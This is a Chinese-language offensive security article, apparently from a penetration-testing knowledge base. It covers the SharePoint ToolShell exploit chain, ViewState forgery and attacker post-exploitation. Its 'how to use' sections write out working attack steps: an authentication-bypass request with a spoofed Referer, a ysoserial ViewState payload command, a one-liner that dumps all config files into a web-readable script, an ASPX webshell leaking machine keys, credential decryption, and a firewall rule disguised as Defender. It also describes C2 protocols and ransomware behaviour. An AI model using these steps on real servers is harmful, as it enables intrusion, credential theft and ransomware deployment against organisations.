---
attack_surface: [认证/授权绕过, 编码/序列化滥用, 协议解析差异]
impact: [远程代码执行, 身份伪造, 权限提升, 信息泄露, 完整性破坏, 可用性破坏]
risk_level: 严重
prerequisites:
  - SharePoint on-premises 的 ASP.NET/IIS 部署与 _layouts、_vti_bin 结构
  - ASP.NET ViewState、machineKey 与 .NET 反序列化基础
  - BDC 模型（.bdcm）与 Client Object Model 请求形态
  - 可发送任意 HTTP 请求的授权测试环境
related_techniques:
  - aspnet-viewstate-deserialization
  - authentication-bypass
  - path-traversal
  - webshell
  - bdc-deserialization
  - parser-desynchronization
difficulty: 高级
tools:
  - curl
  - Burp Suite
  - ysoserial.net
  - ViewStateGenerator.exe
  - ysodom
  - SharePointURLBrute.py
  - aspnet_regiis.exe
---

# Microsoft SharePoint — ToolShell 利用链、后利用配方与 BDC/Web Part 对象构造 RCE

> 关联文档：[Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) · [IIS](../../Web%20Servers%20&%20Middleware/IIS/README.md) · [File Inclusion/Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Microsoft SharePoint（on-premises）构建在 ASP.NET/IIS 之上，ViewState、web.config、webshell 等经典攻击面与数百个专有 ASPX 页面、Web 服务叠加，使暴露面和信任边界都远多于普通 ASP.NET 站点。2025 年 7 月的 ToolShell 链由两条原语组成：CVE-2025-49706 的前门认证绕过（`PostAuthenticateRequestHandler` 在 `Referer` 为 `/_layouts/SignOut.aspx`、`/_layouts/14/SignOut.aspx` 或 `/_layouts/15/SignOut.aspx` 时跳过认证检查）<sup>[7][8][14]</sup>，以及 CVE-2025-49704 的不安全 XML 反序列化（向 `ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx` POST `MSOtlPn_Uri` / `MSOtlPn_DWP`，用 Web Part 标记实例化 `ExcelDataSet` 的 `CompressedDataTable`，经 `BinarySerialization.Deserialize` 触发 `ExpandedWrapper` gadget）<sup>[7][2]</sup>。CVE-2025-53770 是 49704 的补丁绕过（CWE-502，CVSS 9.8），CVE-2025-53771 是 49706 的补丁绕过（在 `ToolPane.aspx` 路径末尾加 `/`；MSRC 同时给 53771 标注路径遍历描述）<sup>[4][15][7][8]</sup>。另一条野外路径是 machineKey/ViewState：从 `web.config` 或 `spinstall0.aspx` 取得 `validationKey`/`decryptionKey`，再用 ysoserial 伪造 `__VIEWSTATE`/ASPXAUTH<sup>[8][5]</sup>。拿到执行权后，野外配方覆盖配置文件外带、ASPX webshell、AK47C2 双通道 C2、X2ANYLOCK 勒索、应用池账号横向与主机防火墙降级；另有两类不依赖传统 formatter 的对象构造 sink——BDC 模型的 `Type.GetType` 加反射属性赋值（CVE-2026-63520），以及 Web Part Register-directive 的检查/重组不同步（CVE-2026-65660）。本文名词：**ToolShell** 指 2025 年 7 月披露的 SharePoint 利用链；**machineKey** 指 ASP.NET 的 `validationKey`/`decryptionKey`，决定 ViewState 与 ASPXAUTH 的签名与加密；**BDC** 是 Business Data Connectivity，模型以 `.bdcm` XML 描述 LOB 类型并存入 `BusinessDataMetadataCatalog`；**Register directive** 是 Web Part 标记里声明控件类型与命名空间的前缀指令。

## 1.1 攻击面

| 攻击面 | 入口 | 认证要求 | 直接后果 |
|---|---|---|---|
| 前门认证绕过 | `/_layouts/15/ToolPane.aspx` + `Referer: /_layouts/SignOut.aspx`（野外也见完整 URI） | 无 | 跳过认证，到达 ToolPane 解析器 |
| ToolPane 反序列化 | `POST /_layouts/15/ToolPane.aspx/?DisplayMode=Edit&a=/ToolPane.aspx`，参数 `MSOtlPn_Uri` / `MSOtlPn_DWP` | 单独 49704 需 Site Owner；与 49706 链后未认证 | `ExcelDataSet.CompressedDataTable` → `BinarySerialization.Deserialize` → `ExpandedWrapper` 代码执行 |
| machineKey / ViewState | 泄露或公开示例的 `validationKey`/`decryptionKey` | 有密钥或目标接受无 MAC 的 ViewState | 伪造 `__VIEWSTATE`/ASPXAUTH，横向或持久化 |
| BDC 模型对象构造 | `/_api/web/folders`、`Files/add`、`/_vti_bin/client.svc/ProcessQuery` | 授权身份 + `X-RequestDigest`；CVE-2026-55040 可转为未认证 | 反射属性赋值 → `Process.Start()` / `LosFormatter.Deserialize` RCE |
| Web Part Register 解析 | `ToolPane` 的 markup 解析器；`/_layouts/15/AddGallery.aspx?DisplayMode=Edit&a=/ToolPane.aspx` | 匿名可达的 Web Part 页 + 缺 June 2026 认证修复；否则低权账号或另一认证绕过 | SafeControls/类型检查绕过 → `XamlServices.Parse()` → RCE |
| 后利用写盘与凭据 | LAYOUTS 目录、`web.config`、应用池账号 | 已有 `w3wp.exe` 执行权 | webshell 持久化、横向移动、勒索 |

## 1.2 分类依据

按信任边界把本文内容分成四层，便于决定先测什么、补丁后还剩什么：

- **前门与 ToolPane 页面**：CVE-2025-49706 决定能否匿名到达页面（Referer SignOut 绕过），CVE-2025-49704 决定能否通过 ToolPane 的 Web Part/XML 反序列化执行代码；CVE-2025-53770/53771 分别是这两者的补丁绕过，不是四个独立入口。
- **序列化信任边界**：ToolShell 本体是 XML/DataSet 反序列化（49704/53770）；ViewState 伪造是另一条边界——machineKey 泄露或公开示例密钥使 `__VIEWSTATE` 可被签名伪造（Eye/Check Point 观察到的后利用/初始访问路径）。
- **后利用行为**：配置文件外带、webshell、AK47C2、X2ANYLOCK、横向、持久化、防火墙降级是拿到 `w3wp.exe` 执行权之后的配方，不是漏洞本体，检测价值落在主机与网络特征上。
- **对象构造 sink**：BDC 模型把 XML 当对象图描述，靠 `Type.GetType` 与反射 setter 构造任意类型；Web Part Register-directive 则利用「被检查的片段」与「最终解析的文本」不是同一份。两者都可能在不存在传统 formatter 调用的情况下达成代码执行，修补面也不同：前者收紧 `.bdcm` 上传/执行权限与类型解析，后者依赖 June 2026 认证修复与 August 2026 的 parser 修复。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

SharePoint 的指纹可以先从静态资源、WCF 端点、`init.js` 与标准 layouts 路径取得。以下命令中的 `<host>` 是占位符，替换为目标地址：

```bash
# favicon hash and keywords
curl -s https://<host>/_layouts/15/images/SharePointHome.png
curl -s https://<host>/_vti_bin/client.svc | file -  # returns WCF/XSI

# version leakage (often in JS)
curl -s https://<host>/_layouts/15/init.js | grep -i "spPageContextInfo"

# interesting standard paths
/_layouts/15/ToolPane.aspx               # vulnerable page used in 2025 exploit chain
/_vti_bin/Lists.asmx                     # legacy SOAP service
/_catalogs/masterpage/Forms/AllItems.aspx

# enumerate sites & site-collections (requires at least Anonymous)
python3 Office365-ADFSBrute/SharePointURLBrute.py -u https://<host>
```

各探测点的判断如下：

| 探测点 | 线索 | 说明 |
|---|---|---|
| `/_layouts/15/images/SharePointHome.png` | favicon 哈希与图片特征 | 可确认 layouts 静态资源可达，并作为指纹输入 |
| `/_vti_bin/client.svc` | 返回 WCF/XSI 类型响应 | `file -` 只用于确认响应形态；端点可达不代表匿名可调用 |
| `/_layouts/15/init.js` | `spPageContextInfo` 等站点上下文 | 版本信息常在 JS 中泄露，具体字段以目标响应为准 |
| `/_layouts/15/ToolPane.aspx` | 页面存在并可响应 | 2025 利用链使用的页面；存在性本身不等于可利用 |
| `/_vti_bin/Lists.asmx` | SOAP 服务描述 | 旧版列表服务，可作为攻击面枚举项 |
| `/_catalogs/masterpage/Forms/AllItems.aspx` | 母版页库 | 可暴露站点结构、文件与权限线索 |
| `SharePointURLBrute.py` | 站点与站点集枚举 | 至少需要 Anonymous 权限；工具来源未给出 |

状态码只当线索：`200` 可能是匿名可读，也可能是统一回退页；`401`/`403` 说明端点存在但需要认证；`302` 常见于跳转登录页。不要把单一状态码当作漏洞存在的证据，也不要仅凭 `200` 判定匿名可访问。

## 2.2 前置条件与限制

| 场景 | 前置条件 | 限制与边界 |
|---|---|---|
| ToolShell 四 CVE | SharePoint Enterprise Server 2016 / Server 2019；49706 与 53770/53771 还影响 Subscription Edition。修复构建：49704/49706 的 2016 < 16.0.5508.1000、2019 < 16.0.10417.20027，49706 的 SE < 16.0.18526.20424；53770/53771 的 2016 < 16.0.5513.1001、2019 < 16.0.10417.20037、SE < 16.0.18526.20508。SharePoint Online 不受影响。 | 利用会投放 payload，只能在授权环境复现；KB 补丁号未在本文核对，按 MSRC 公告的 Security Updates 表执行。 |
| CVE-2025-53770 | 目标缺少 2025-07-20 的 53770 修复；若走 machineKey/ViewState 路径则需有效密钥 | 53770 是 49704 的补丁绕过；ViewState 伪造是另一条路径，不要把两者混为同一机制 |
| CVE-2025-53771 | 目标缺少 53771 修复；在 `ToolPane.aspx` 路径末尾加 `/` 可绕过 49706 的修复 | 公告同时有 path traversal 与 improper authentication 两条描述；公开分析给出的机制是路径检查绕过 |
| BDC 对象构造 | 可创建 `BusinessDataMetadataCatalog`、上传 `.bdcm`、调用 `ProcessQuery` | 正常需要授权身份与 `X-RequestDigest`；独立认证绕过可去掉这两项前提；`.bdcm` 上传/执行权限是安全边界 |
| Register parser | 匿名可达的 `WebPartPage` + `WebPartZone`，且构建缺少 June 2026 认证修复 | 否则需要低权认证账号或另一独立认证绕过；parser 缺陷在 August 2026 更新中修复 |
| 后利用配方 | 已在 Web 层取得命令执行，LAYOUTS 可写，配置文件可读 | 匿名下载 `debug_dev.js` 的原因与条件未说明；应用池账号复用程度因企业而异 |
| 工具链 | `ysoserial.net`、`ViewStateGenerator.exe`、`ysodom` 等可执行 | `ysodom`、`ViewStateGenerator.exe`、`SharePointURLBrute.py`、`Potato` 均未给出仓库或安装来源 |

---

# 0x03 2025 ToolShell 利用链（CVE-2025-49704 / 49706 / 53770 / 53771）

## 3.1 链的组成与已验证分析

CISA 的技术分析记录了 ToolShell 利用产物与检测指引，可在授权实验室中安全复现指标<sup>[6]</sup>。理解利用内部机制可参考 Securelist 对 `ToolPane.aspx` 代码路径与 payload 行为的分析<sup>[7]</sup>。应优先采用经过验证的分析，而不是推测性的 GitHub 仓库：Eye Security 明确撤下了未验证 ToolShell PoC 的链接，并指出有效链不需要文件写入<sup>[8]</sup>。

四个 CVE 在链中的分工如下：

| CVE | 环节 | 关键原语 |
|---|---|---|
| CVE-2025-49704 | 不安全 XML 反序列化（MSRC 归类 code injection，CWE-94） | `MSOtlPn_DWP` 的 Web Part 标记实例化 `ExcelDataSet.CompressedDataTable`，经 `BinarySerialization.Deserialize` 触发 `ExpandedWrapper`；单独利用需 Site Owner |
| CVE-2025-49706 | 前门认证绕过 | `Referer: /_layouts/SignOut.aspx` 使 `PostAuthenticateRequestHandler` 跳过认证检查 |
| CVE-2025-53770 | 代码执行（49704 的补丁绕过） | 2025-07-08 的缓解只把 `ExcelDataSet` 标记为不安全，需手动运行配置升级才生效；2025-07-20 更新引入的 `XmlValidator` 才覆盖根因；CWE-502，CVSS 9.8，野外利用 |
| CVE-2025-53771 | 认证绕过补丁绕过（MSRC 另标路径遍历） | 在 `ToolPane.aspx` 路径末尾加 `/` 绕过 49706 的修复 |

> 受影响产品范围：SharePoint Enterprise Server 2016 与 Server 2019；49706/53770/53771 还影响 Subscription Edition；SharePoint Online 在 Microsoft 365 中不受影响<sup>[1]</sup>。具体修复构建见 2.2。

## 3.2 CVE-2025-49704 — ToolPane.aspx 代码注入

### 3.2.1 机制

`CVE-2025-49704` 是 `ToolPane.aspx` Web Part 预览/属性解析路径上的不安全 XML 反序列化（Microsoft 归类为 code injection，CWE-94，CVSS 8.8；单独的 49704 需要至少 Site Owner 身份）<sup>[2]</sup>。实际利用向 `/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx` POST 两个表单参数 `MSOtlPn_Uri` 与 `MSOtlPn_DWP`；`MSOtlPn_DWP` 携带 Web Part 标记，实例化 `Microsoft.PerformancePoint.Scorecards.ExcelDataSet`，把恶意数据放进 `CompressedDataTable` 属性。读取 `DataTable` 属性时 `GetObjectFromCompressedBase64String` 对 Base64+gzip 数据调用 `BinarySerialization.Deserialize`，其中 `ExpandedWrapper` 对象绕过 XmlValidator 的类型白名单并执行代码<sup>[7]</sup>。

### 3.2.2 怎么用

请求骨架：`POST /_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx`，`Content-Type: application/x-www-form-urlencoded`，正文为 `MSOtlPn_Uri=.../_controltemplates/15/AclEditor.ascx&MSOtlPn_DWP=<Web Part 标记>`。单独的 49704 利用需要已认证的 Site Owner；与 49706 组合后才可未认证<sup>[2][7]</sup>。

### 3.2.3 条件与失败场景

- 单独的 49704 需要 Site Owner 权限（MSRC FAQ）<sup>[2]</sup>。
- 依赖 ToolPane 的 `GetPartPreviewAndPropertiesFromMarkup` 路径和 `ExcelDataSet` 控件；补丁会更新 XmlValidator/安全控件列表<sup>[7]</sup>。
- 微软 2025-07-08 的修复只把 `ExcelDataSet` 标记为不安全，需要手动运行 SharePoint Products Configuration Wizard 才生效；未运行配置升级的服务器仍可利用<sup>[7]</sup>。

## 3.3 CVE-2025-49706 — 认证绕过

### 3.3.1 机制

`CVE-2025-49706` 是 `Microsoft.SharePoint.dll` 中 `PostAuthenticateRequestHandler` 的逻辑缺陷：当 HTTP `Referer`（原文写作 Referrer）等于 `/_layouts/SignOut.aspx`、`/_layouts/14/SignOut.aspx` 或 `/_layouts/15/SignOut.aspx`（大小写不敏感）时，两个本应抛出未授权异常的检查分支被跳过。CWE-287，CVSS 6.5<sup>[7][14]</sup>。

### 3.3.2 怎么用

实际请求：`POST /_layouts/15/ToolPane.aspx/?DisplayMode=Edit&a=/ToolPane.aspx`，带 `Referer: /_layouts/SignOut.aspx`（野外也见完整 URI `https://<victim>/_layouts/SignOut.aspx`）。Eye Security 的 IIS 日志样本显示了该 Referer 与随后对 `spinstall0.aspx` 的 GET<sup>[8]</sup>。

### 3.3.3 条件与失败场景

- 根站点启用 MFA/SSO 不构成防护，只要 `PostAuthenticateRequestHandler` 仍信任该 Referer<sup>[7]</sup>。
- 2025-07-08 补丁增加了对 `ToolPane.aspx` 路径的检查；该检查可被 53771 绕过（见 3.5）<sup>[7]</sup>。
- 前端代理改写/剥离 Referer 时，绕过失败。
- 受影响构建见 2.2；请求形态见 3.3.2，完整请求头样例本文未给出；不要把本节当作独立版本判定依据。

## 3.4 CVE-2025-53770 — 49704 的补丁绕过（XML/DataSet 反序列化 → RCE）

### 3.4.1 机制

`CVE-2025-53770` 是 `CVE-2025-49704` 的补丁绕过：2025-07-08 的修复没有真正修根因，只是把 `ExcelDataSet` 标记为不安全，且需要手动配置升级；2025-07-20 的更新用新的 `XmlValidator` 正确校验 XML 元素类型，这才覆盖 49704 的根因。微软将其归类为 deserialization of untrusted data（CWE-502），CVSS 9.8，并确认野外利用<sup>[4][7][8]</sup>。MSRC 的 FAQ 明确：53770 的更新比 49704 的更新提供更稳健的保护；53771 的更新比 49706 的更新更稳健<sup>[4]</sup>。

### 3.4.2 怎么用

下面这段命令属于另一条路径：拿到 machineKey 后伪造 ViewState，不是 53770 本身的利用步骤。Eye Security 在野外观察到攻击者先通过 `spinstall0.aspx` 读取 ValidationKey/DecryptionKey，再用 ysoserial 生成 `__VIEWSTATE` 并请求 `/_layouts/15/success.aspx?__VIEWSTATE=...`<sup>[8]</sup>。

```cmd
ysoserial.exe -g TypeConfuseDelegate -f Json.Net -o raw -c "cmd /c whoami" |
    ViewStateGenerator.exe --validation-key <hex> --decryption-key <hex> -o payload.txt
```

### 3.4.3 条件与失败场景

- 53770 的利用依赖 ToolPane/ExcelDataSet 反序列化路径和未修补构建<sup>[7]</sup>。
- ViewState 伪造路径要求 machineKey 与目标应用匹配；只拿到其他站点或示例配置中的密钥不会生效<sup>[8]</sup>。
- 未签名 ViewState 只在目标页面/formatter 接受无 MAC 值时成立；这不是 53770 的机制，而是 ViewState 配置问题<sup>[8]</sup>。
- 反序列化 gadget 受目标 .NET 版本与可用程序集限制。
- 受影响构建按 2.2 的构建阈值核对。

## 3.5 CVE-2025-53771 — 认证绕过补丁绕过（MSRC 另标路径遍历）

### 3.5.1 机制

`CVE-2025-53771` 是 `CVE-2025-49706` 的补丁绕过。2025-07-08 补丁在 `PostAuthenticateRequestHandler` 中加入对 `ToolPane.aspx` 路径的检查；Securelist 发现只需在请求的 `ToolPane.aspx` 路径末尾加一个 `/` 即可绕过，微软随后以 53771 修复<sup>[7][8]</sup>。MSRC 的 53771 公告同时包含「路径遍历」描述（Improper limitation of a pathname...），但公开分析中给出的可复现机制是上述路径检查绕过；引用页没有给出 `Source` 参数或 `web.config` 读取细节<sup>[15][1]</sup>。

### 3.5.2 怎么用

触发请求与 3.3 相同，只是 `ToolPane.aspx` 后带 `/`：`POST /_layouts/15/ToolPane.aspx/?DisplayMode=Edit&a=/ToolPane.aspx` + `Referer: /_layouts/SignOut.aspx`<sup>[7]</sup>。若按 MSRC 的路径遍历描述评估，应测试路径规范化差异；不要使用未在原文出现的 `Source=../../../../web.config` 断言。

### 3.5.3 条件与失败场景

- 补丁后的构建改为允许列表检查（`SignOut.aspx` + 静态资源路径）<sup>[7]</sup>。
- 前端代理规范化路径可能影响绕过。
- 不要把 53771 当作独立的文件读取漏洞；本文未找到 `Source` 参数读 `web.config` 的原文依据。
- 所需认证状态：未认证可达取决于 49706/53771 链；见 3.3、3.6。

## 3.6 Ink Dragon 观察到的 ToolShell 工作流

### 3.6.1 观察到的四步

Check Point 报告 Ink Dragon 在 2025 年 7 月的 ToolShell 利用波次中进行大规模扫描，并把 ToolShell 描述为认证绕过 + 不安全反序列化的组合（49706/53771 与 49704/53770）<sup>[5]</sup>。这波利用发生在 2025-07-08 补丁之后，是 N-day，不是「修复前数月」<sup>[8]</sup>。野外可见的步骤：

* **Referer 绕过认证**——向 `/_layouts/15/ToolPane.aspx/?DisplayMode=Edit&a=/ToolPane.aspx` 发送 POST，带 `Referer: /_layouts/SignOut.aspx`（或完整 URI）；`PostAuthenticateRequestHandler` 跳过认证（CVE-2025-49706/53771）<sup>[7][8]</sup>。
* **同一 POST 携带 Web Part/XML payload**——正文是 `MSOtlPn_Uri`/`MSOtlPn_DWP`，经 ExcelDataSet/CompressedDataTable 进入 `BinarySerialization.Deserialize`（CVE-2025-49704/53770）<sup>[7]</sup>。
* **互联网规模扫描**——Eye Security 扫描 23,000+ 台 SharePoint，确认 400+ 台被攻陷；Check Point 也观察到 mass scanning<sup>[8][5]</sup>。machineKey 字典重放的说法在 [5] 正文中没有；[8] 说攻击者主要目标是 machine key 外带，用于后续 ViewState 伪造。
* **后续阶段**——成功后投放 loader/PowerShell stager：转储 `web.config`、植入 `spinstall0.aspx` webshell、用 PrintNotifyPotato 提权<sup>[8][5]</sup>。

### 3.6.2 与四个 CVE 的映射

| 工作流步骤 | 标注的 CVE | 本文对应技术节 |
|---|---|---|
| Referer 绕过认证 | CVE-2025-49706 / CVE-2025-53771 | 3.3、3.5 |
| Web Part/XML payload | CVE-2025-49704 / CVE-2025-53770 | 3.2、3.4 |
| machineKey 外带/ViewState 伪造 | 未标 CVE（后利用） | 3.4.2、4.x |
| loader/webshell/Potato | 未标 CVE | 3.6.1、0x04 |

口径说明：Unit42 表把 53771 标为 path traversal（与 MSRC 公告一致），Securelist/Eye 的机制是 49706 的补丁绕过；两者是公告描述与 exploit 分析的区别，不要合并为同一原语。

### 3.6.3 条件与失败场景

- 需要目标构建同时缺少 49704/49706（或对应的 53770/53771）修复；时间线是 2025-07-08 修补、2025-07-17 起利用，不是「修复前数月」<sup>[8]</sup>。
- machineKey 字典重放只对复制了公开示例密钥的站点有效；密钥唯一的站点不受影响。
- loader、webshell 与 Potato 的具体工具和参数未展开；Potato 提权需另行确认。
- 该工作流是厂商观察到的入侵样本，不等于所有 ToolShell 利用都按此顺序执行。

---

# 0x04 野外后利用配方

以下配方来自 Unit42 与 Check Point 的入侵分析，前提是攻击者已经在 SharePoint Web 层取得命令执行。它们描述的是行为模式，不是新的入口漏洞。

## 4.1 配置文件外带（variation-1）

### 4.1.1 机制

用 `cmd for /R` 遍历 `C:\inetpub\wwwroot`，把所有 `*.config` 追加写入 `LAYOUTS\debug_dev.js`<sup>[1]</sup>。Unit42 只说明该文件收集 web.config 内容；「可匿名下载」与「包含全部敏感配置」在 [1] 中没有原文依据，是否可读取决于 LAYOUTS/站点的匿名访问配置。

### 4.1.2 怎么用

```cmd
cmd.exe /c for /R C:\inetpub\wwwroot %i in (*.config) do @type "%i" >> "C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\debug_dev.js"
```

### 4.1.3 条件与失败场景

- 执行命令的上下文必须能写 `LAYOUTS` 目录；权限不足时追加失败。
- `debug_dev.js` 可匿名下载的前提未说明，可能依赖该目录或站点的匿名读配置。
- 路径使用 `16\TEMPLATE`；与 4.3 的 `15\TEMPLATE` 不一致，源未解释是否为版本差异。
- 若 `wwwroot` 下没有可读的 `*.config`，外带内容为空。

## 4.2 Base64 编码的 ASPX webshell（variation-2）

### 4.2.1 机制

用 `powershell.exe -EncodedCommand` 把 ASPX shell 写到 `LAYOUTS\spinstall0.aspx`。Unit42 说该 shell 可读取 `ValidationKey`、`DecryptionKey` 与 `CompatibilityMode`，用于伪造 ViewState<sup>[1]</sup>。「轮换 machine key」是防守建议（[8]），不是 shell 暴露的端点。

### 4.2.2 怎么用

```powershell
powershell.exe -EncodedCommand <base64>
```

解码后的 payload 示例（shortened）：

```csharp
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Security.Cryptography" %>
<script runat="server">
    protected void Page_Load(object sender, EventArgs e){
        Response.Write(MachineKey.ValidationKey);
        // echo secrets or invoke cmd
    }
</script>
```

写入路径：

```text
C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\spinstall0.aspx
```

### 4.2.3 条件与失败场景

- 示例为节略版本，`<base64>` 需要按目标补全，不能直接复制执行。
- `LAYOUTS` 必须可写，且 ASP.NET 必须允许该目录下的 ASPX 执行。
- 写入路径使用 `16\TEMPLATE`；4.3 使用 `15\TEMPLATE`，两者差异源未解释。
- 落地文件可能被杀软或文件完整性监控发现；4.3 的混淆变体针对这类检测。

## 4.3 混淆变体（variation-3）

### 4.3.1 机制

与 4.2 相同的 shell，但做了三点变化<sup>[1]</sup>：

* 投放在 `...\15\TEMPLATE\LAYOUTS\`
* 变量名缩减为单字母
* 加入 `Thread.Sleep(<ms>)`，用于沙箱规避与基于时序的 AV 绕过。

### 4.3.2 怎么用

该变体没有给出完整样本，操作上就是在 4.2 的 ASPX shell 基础上应用上述三项修改，并重新编码为 `powershell.exe -EncodedCommand` 的 Base64 参数。

### 4.3.3 条件与失败场景

- `Thread.Sleep` 的具体毫秒值未给出，无法复刻精确时序。
- 完整样本未给出，单字母变量名与路径替换需要自行完成。
- `15\TEMPLATE` 与 4.2 的 `16\TEMPLATE` 并存，源未解释是否为版本差异；路径不存在时写入失败。

## 4.4 AK47C2 多协议后门与 X2ANYLOCK 勒索软件（2025–2026 观察）

### 4.4.1 机制

Unit42「Project AK47」的应急响应调查显示，攻击者在 ToolShell 链取得初始 RCE 后，会在 SharePoint 环境中部署双通道 C2 植入与勒索软件<sup>[3]</sup>。

### 4.4.2 组件与通信格式

#### AK47C2 — `dnsclient` 变体

* 硬编码 DNS 服务器 `10.7.66.10`，与权威域名 `update.updatemicfosoft.com` 通信。
* 消息是 JSON 对象，用静态密钥 `VHBD@H` 做 XOR 加密，再十六进制编码后嵌入**子域标签**。

  ```json
  {"cmd":"<COMMAND>","cmd_id":"<ID>"}
  ```

* 长查询会被分块，并以 `s` 为前缀，服务端再重组。
* 服务端在 TXT 记录中回复，使用相同的 XOR/十六进制方案：

  ```json
  {"cmd":"<COMMAND>","cmd_id":"<ID>","type":"result","fqdn":"<HOST>","result":"<OUTPUT>"}
  ```

* 202504 版本引入了简化格式 `<COMMAND>::<SESSION_KEY>` 与分块标记 `1`、`2`、`a`。

#### AK47C2 — `httpclient` 变体

* 复用完全相同的 JSON 与 XOR 例程，但通过 `libcurl`（`CURLOPT_POSTFIELDS` 等）把十六进制 blob 放在 **HTTP POST body** 中发送。
* 相同的任务/结果工作流支持：任意 shell 命令执行；动态 sleep 间隔与 kill-switch 指令。

#### X2ANYLOCK 勒索软件

* 64 位 C++ payload，通过 DLL side-loading 加载（见下）。
* 文件数据使用 AES-CBC 加密，AES 密钥用 RSA-2048 封装，随后追加扩展名 `.x2anylock`。
* 递归加密本地驱动器与发现的 SMB 共享，跳过系统路径。
* 释放明文说明 `How to decrypt my data.txt`，内嵌静态 **Tox ID** 用于谈判。
* 内置 **kill-switch**：

  ```c
  if (file_mod_time >= "2026-06-06") exit(0);
  ```

#### DLL side-loading 链

1. 攻击者把 `dllhijacked.dll`/`My7zdllhijacked.dll` 写到合法 `7z.exe` 旁边。
2. SharePoint 派生的 `w3wp.exe` 启动 `7z.exe`，后者因 Windows 搜索顺序加载恶意 DLL，在内存中调用勒索软件入口点。
3. 另有观察到的 LockBit loader（`bbb.msi` ➜ `clink_x86.exe` ➜ `clink_dll_x86.dll`）解密 shellcode，并对 `d3dl1.dll` 执行 **DLL hollowing** 以运行 LockBit 3.0。

> [!INFO]
> X2ANYLOCK 中的同一静态 Tox ID 也出现在泄露的 LockBit 数据库中，提示可能存在附属团伙重叠。

### 4.4.3 条件与失败场景

- 硬编码的 DNS 服务器、域名与静态 XOR 密钥都是强特征，出站封锁或流量匹配即可破坏 C2。
- X2ANYLOCK 的 kill-switch 以特定对象的 Data Modified 时间戳为界：2026-06-06 当天或之后终止自身，用于潜在规避检测<sup>[3]</sup>；该日期已过，样本行为可能受影响。
- Tox ID 与样本 SHA256 见 [3] 的 Indicators of Compromise 一节与 Table 2；例如 Tox ID `3DCE1C43491FC92EA7010322040B254FDD2731001C2DDC2B9E819F0C946BDC3CD251FA3B694A`，`7z.exe` SHA256 `e7a7cd756dfeacbdc8caa0d431f9192cb10d62da119b138fca65276ff4ab6958`。可据此做哈希级 IOC 匹配<sup>[3]</sup>。
- `[!INFO]` 中的附属团伙重叠只是基于同一 Tox ID 的推断，不是已确认的归因<sup>[3]</sup>。
- dnsclient/httpclient 由 ToolShell 投放；X2ANYLOCK 与 DLL side-loading loader 属于后续阶段，不要假定它们都走同一入口<sup>[3]</sup>。

## 4.5 从 SharePoint 战利品到横向移动

### 4.5.1 机制

* **解密受保护配置节**——Check Point 只说明攻击者解密本地存储的配置 blob 与凭据，从而取得 IIS worker/app-pool 账号密码<sup>[5]</sup>。`aspnet_regiis.exe -px "connectionStrings" C:\\temp\\conn.xml -pri` 是 ASP.NET 通用配置解密命令，源文把它归到 Ink Dragon；该命令与 SQL 登录/SMTP 中继的具体收获未在 [5] 原文中找到，保留时应标为源文补充。
* **跨场复用应用池账号**——[5] 说企业常为每个前端复用同一 service credential，取得一个 IIS 凭据即可登录 sibling IIS hosts；原文提到 RDP 与 SMB，未提 WinRM、psexec 或口令喷洒<sup>[5]</sup>。
* **内部复用泄露的 `<machineKey>`**——即使互联网边界已打补丁，复用同一 `validationKey`/`decryptionKey` 仍可在互相信任的内部 SharePoint 区之间进行 ViewState 横向利用。

### 4.5.2 怎么用

命令骨架为 `aspnet_regiis.exe -px "connectionStrings" C:\\temp\\conn.xml -pri`，`appSettings` 用同样形式替换节名。随后用解出的账号依次尝试 SMB、RDP、WinRM；本地管理员权限下可落到 `psexec`、`sc create` 或计划任务。

### 4.5.3 条件与失败场景

- `-pri` 参数的含义未解释，可能需要额外的容器或提供程序上下文。
- 解密成功依赖应用池身份对 RSA 密钥容器的访问权限；权限不足时导出失败。
- 账号复用不是普遍事实；目标企业为每个前端使用独立账号时，横向路径中断。
- SMB/RDP/WinRM 被网络分段阻断时，凭据本身不足以横向。

## 4.6 2025 入侵中观察到的持久化模式

### 4.6.1 机制

* **计划任务**——创建名为 `SYSCHECK`（或其他健康主题名称）的一次性任务，参数为 `/ru SYSTEM /sc once /st <hh:mm>`，用于引导下一阶段 loader（常见为改名的 `conhost.exe`）。由于只运行一次，除非保留历史任务 XML，遥测常常错过<sup>[5]</sup>。
* **伪装服务**——通过 `sc create` 安装服务（[5] 明确举了 `WindowsTempUpdate` 一例；源文另举的 `WaaSMaintainer`/`MicrosoftTelemetryHost` 未在 [5] 找到），指向 side-loading 三件套所在目录。这些二进制保留原始 AMD/Realtek/NVIDIA 签名但被改名；比对磁盘文件名与 PE 的 `OriginalFileName` 是快速完整性检查<sup>[5]</sup>。

### 4.6.2 怎么用

计划任务用 `schtasks` 或等价接口创建，服务用 `sc create` 创建；两者都指向下一阶段 loader 或 side-loading 三件套。检测时优先保留历史任务 XML，并核对服务二进制路径与签名主体。

### 4.6.3 条件与失败场景

- 任务名与服务名只是示例（「such as」），不是固定 IOC。
- 创建 SYSTEM 任务或服务需要管理员权限；权限不足时持久化失败。
- 一次性任务在运行后可能从实时遥测中消失，必须依赖历史记录。
- 签名与文件名不一致能暴露改名二进制；若攻击者使用未签名载荷，该方法不适用。

## 4.7 放行 relay 流量的主机防火墙降级

### 4.7.1 机制

Ink Dragon 经常添加一条宽松的出站规则，伪装成 Defender 维护，让 ShadowPad/FinalDraft 流量可从任意端口外联<sup>[5]</sup>：

```cmd
netsh advfirewall firewall add rule name="Microsoft MsMpEng" dir=out action=allow program="C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe" enable=yes profile=any
```

由于规则在本地创建（不通过 GPO），且 `program=` 指向合法的 Defender 二进制，多数 SOC 基线会忽略它，但它实际打开了 **Any ➜ Any** 出站<sup>[5]</sup>。

### 4.7.2 怎么用

直接在主机上执行上述 `netsh advfirewall` 命令即可添加规则；规则名为 `Microsoft MsMpEng`，程序指向 `MsMpEng.exe`，`profile=any` 覆盖所有网络配置文件。

### 4.7.3 条件与失败场景

- 需要本地管理员权限才能新增防火墙规则。
